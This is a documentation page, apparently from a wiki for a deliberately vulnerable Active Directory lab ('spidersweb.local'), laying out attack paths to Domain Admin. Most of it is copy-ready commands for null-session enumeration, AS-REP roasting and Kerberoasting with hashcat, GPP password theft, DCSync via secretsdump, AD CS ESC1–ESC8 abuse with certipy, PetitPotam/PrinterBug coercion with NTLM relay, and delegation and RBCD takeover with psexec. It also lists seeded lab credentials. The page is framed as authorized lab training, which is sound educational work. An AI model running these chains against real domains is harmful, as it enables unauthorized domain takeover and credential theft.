# Attack Paths

The chains this lab is built to teach, in roughly the order you would hit them black-box: **anonymous recon → first credential → domain foothold → Domain Admin**, plus the AD CS and relay/coercion side-quests. Run everything from the `kali` VM.

> Lab only. Assumes the isolated Ludus range this role deployed, that you own it, and that you are authorized to attack it. This mirrors the repo's `attack-path.md`.

## Set up Kali

IPs are `10.<range>.10.x`. Set shell vars (replace `R` with your range number):

```bash
export DC=10.R.10.10 DOMAIN=spidersweb.local DCHOST=DC01.spidersweb.local
echo "$DC $DCHOST DC01 spidersweb.local" | sudo tee -a /etc/hosts   # Kerberos needs names
```

| Thing | Value |
|---|---|
| Domain | `spidersweb.local` (`SPIDERSWEB`) |
| DC / CA | `DC01` — `10.R.10.10` |
| Member | `SRV02` — `10.R.10.11` |
| DCSync + ESC7 principal | `lolth` |
| GPP cpassword | `anansi` / `Local*8` |
| Constrained-deleg | `svc_mordred` / `Winter2024!` → `CIFS/DC01` |
| RBCD | `arasta` has `GenericWrite` over `SRV02$` |
| Cert templates | `VulnESC1` `VulnESC2` `VulnESC3` `VulnESC4` (CA `vuln-lab-CA`) |

## TL;DR — shortest path to DA (3 steps, no admin creds)

```bash
nxc smb $DC -u '' -p '' --users                                   # 1) null session -> user list
impacket-GetNPUsers $DOMAIN/ -usersfile users.txt -dc-ip $DC -format hashcat -outputfile asrep.txt
hashcat -m 18200 asrep.txt rockyou.txt                            # 2) AS-REP -> crack lolth
impacket-secretsdump "$DOMAIN/lolth:Spring2024!"@$DC -just-dc     # 3) lolth holds DCSync -> game over
```

Everything below is there so you can practice each primitive in isolation.

## 0. Anonymous recon

```bash
nxc smb $DC -u '' -p '' --users --shares --pass-pol           # SMB null session
nxc smb $DC -u '' -p '' --rid-brute 5000                      # RID brute if --users is thin
ldapsearch -x -H ldap://$DC -b "dc=spidersweb,dc=local" "(objectClass=user)" sAMAccountName description
```

Two freebies fall out: **passwords in `description`** (`arasta` → `Backup#Admin2024`, `ishkanah` → `Sql$erver2022`) and a full user list for AS-REP roasting.

## 1. AS-REP roast (no creds)

```bash
nxc ldap $DC -u '' -p '' --asreproast asrep.txt
hashcat -m 18200 asrep.txt /usr/share/wordlists/rockyou.txt
```

`lolth` (`Spring2024!`) and `svc_quelaag` (`Autumn2023!`) crack in seconds — `lolth` is the one that matters (step 4).

## 2. Kerberoast (any one cred)

```bash
nxc ldap $DC -u arasta -p 'Backup#Admin2024' --kerberoasting tgs.txt
hashcat -m 13100 tgs.txt /usr/share/wordlists/rockyou.txt
```

`svc_shelob` / `svc_aragog` / `svc_ungoliant` crack (`Summer2023!`, `Password1!`, `Welcome2024!`).

## 3. GPP cpassword (SYSVOL)

```bash
nxc smb $DC -u arasta -p 'Backup#Admin2024' -M gpp_password     # -> anansi / Local*8
```

## 4. Foothold → DA via DCSync

`lolth` was granted **Replicating Directory Changes**. Replicate the hashes:

```bash
impacket-secretsdump "$DOMAIN/lolth:Spring2024!"@$DC -just-dc-user krbtgt
impacket-secretsdump "$DOMAIN/lolth:Spring2024!"@$DC -just-dc-user Administrator
bloodhound-python -d $DOMAIN -u lolth -p 'Spring2024!' -ns $DC -c All --zip   # confirm the DCSync edge
```

Pass-the-hash as Administrator, or forge a golden ticket with KRBTGT.

## 5. AD CS (ESC paths)

Enumerate first — `certipy` labels each by ESC class. Toggle details: [[Toggling ADCS ESC Paths]].

```bash
certipy find -u arasta@spidersweb.local -p 'Backup#Admin2024' -dc-ip $DC -vulnerable -stdout
```

**ESC1** — supply a privileged UPN as SAN, then auth as them:
```bash
certipy req -u arasta@spidersweb.local -p 'Backup#Admin2024' -dc-ip $DC \
  -ca vuln-lab-CA -template VulnESC1 -upn administrator@spidersweb.local
certipy auth -pfx administrator.pfx -dc-ip $DC
```

**ESC2 / ESC3** — ESC2 (`VulnESC2`, Any Purpose) is used like ESC1; ESC3 (`VulnESC3`, enrollment agent) requests on behalf of a privileged user:
```bash
certipy req -u arasta@spidersweb.local -p 'Backup#Admin2024' -dc-ip $DC -ca vuln-lab-CA -template VulnESC3
certipy req -u arasta@spidersweb.local -p 'Backup#Admin2024' -dc-ip $DC -ca vuln-lab-CA \
  -template User -on-behalf-of 'SPIDERSWEB\administrator' -pfx arasta.pfx
```

**ESC4** — `Domain Users` have `GenericAll` on `VulnESC4`; rewrite it into an ESC1 and exploit:
```bash
certipy template -u arasta@spidersweb.local -p 'Backup#Admin2024' -dc-ip $DC -template VulnESC4 -write-default-configuration
```

**ESC6** — SAN injection is on CA-wide, so even the stock `User` template honors a requested SAN:
```bash
certipy req -u arasta@spidersweb.local -p 'Backup#Admin2024' -dc-ip $DC -ca vuln-lab-CA -template User -upn administrator@spidersweb.local
```

**ESC7** — `lolth` holds `ManageCA`+`ManageCertificates`; enable a template or flip the ESC6 flag yourself:
```bash
certipy ca -u lolth@spidersweb.local -p 'Spring2024!' -dc-ip $DC -ca vuln-lab-CA -enable-template SubCA
```

**ESC8** — relay a coerced `DC01$` to the web-enrollment endpoint, get a DC cert, then DCSync:
```bash
certipy relay -target http://$DC/certsrv/certfnsh.asp -template DomainController &
# coerce DC01$ (PetitPotam / PrinterBug) at your listener, then:
certipy auth -pfx dc01.pfx -dc-ip $DC
```

## 6. Relay & coercion

SMB signing is off on SRV02, LDAP signing/channel binding relaxed on the DC, Spooler on.

```bash
# coerce DC01$:
PetitPotam.py -u arasta -p 'Backup#Admin2024' 10.R.10.99 $DC          # MS-EFSR
printerbug.py "$DOMAIN/arasta:Backup#Admin2024"@$DC 10.R.10.99        # MS-RPRN

# relay it:
impacket-ntlmrelayx -t ldap://$DC --escalate-user arasta --no-dump   # LDAP relay -> grant DCSync/RBCD
impacket-ntlmrelayx -t smb://10.R.10.11 -smb2support -socks          # SMB relay to member (signing off)
```

**Unconstrained delegation (SRV02):** if you land admin on SRV02, coerce `DC01$` to it, capture the DC TGT from memory (`Rubeus.exe monitor`), and replay it.

## 7. Constrained delegation (KCD + protocol transition)

`svc_mordred` has an SPN, an allowed-to-delegate-to list (`CIFS/DC01`), and `TRUSTED_TO_AUTH_FOR_DELEGATION`. It is also kerberoastable, so you can get its password without being handed it.

```bash
impacket-getST -spn 'CIFS/DC01.spidersweb.local' -impersonate Administrator "$DOMAIN/svc_mordred:Winter2024!"
export KRB5CCNAME=Administrator@CIFS_DC01.spidersweb.local@SPIDERSWEB.LOCAL.ccache
impacket-secretsdump -k -no-pass DC01.spidersweb.local -just-dc
```

> Want the "Kerberos only" variant? Set `protocol_transition: false` for the account — then you must first capture an inbound forwardable TGS before S4U2Proxy works.

## 8. RBCD (writable computer object)

`arasta` holds `GenericWrite` over `SRV02$`. Add a computer (MachineAccountQuota=10), set RBCD, and take SRV02 over:

```bash
impacket-addcomputer -computer-name 'EVIL$' -computer-pass 'EvilPass123!' -dc-ip $DC "$DOMAIN/arasta:Backup#Admin2024"
impacket-rbcd -delegate-from 'EVIL$' -delegate-to 'SRV02$' -action write -dc-ip $DC "$DOMAIN/arasta:Backup#Admin2024"
impacket-getST -spn 'cifs/SRV02.spidersweb.local' -impersonate Administrator -dc-ip $DC "$DOMAIN/EVIL\$:EvilPass123!"
export KRB5CCNAME=Administrator@cifs_SRV02.spidersweb.local@SPIDERSWEB.LOCAL.ccache
impacket-psexec -k -no-pass SRV02.spidersweb.local
```

---

To confirm the lab is wired up before attacking: [[Verifying the Lab]]. To change which paths exist: [[Toggling Vulnerabilities]] · [[Toggling ADCS ESC Paths]].
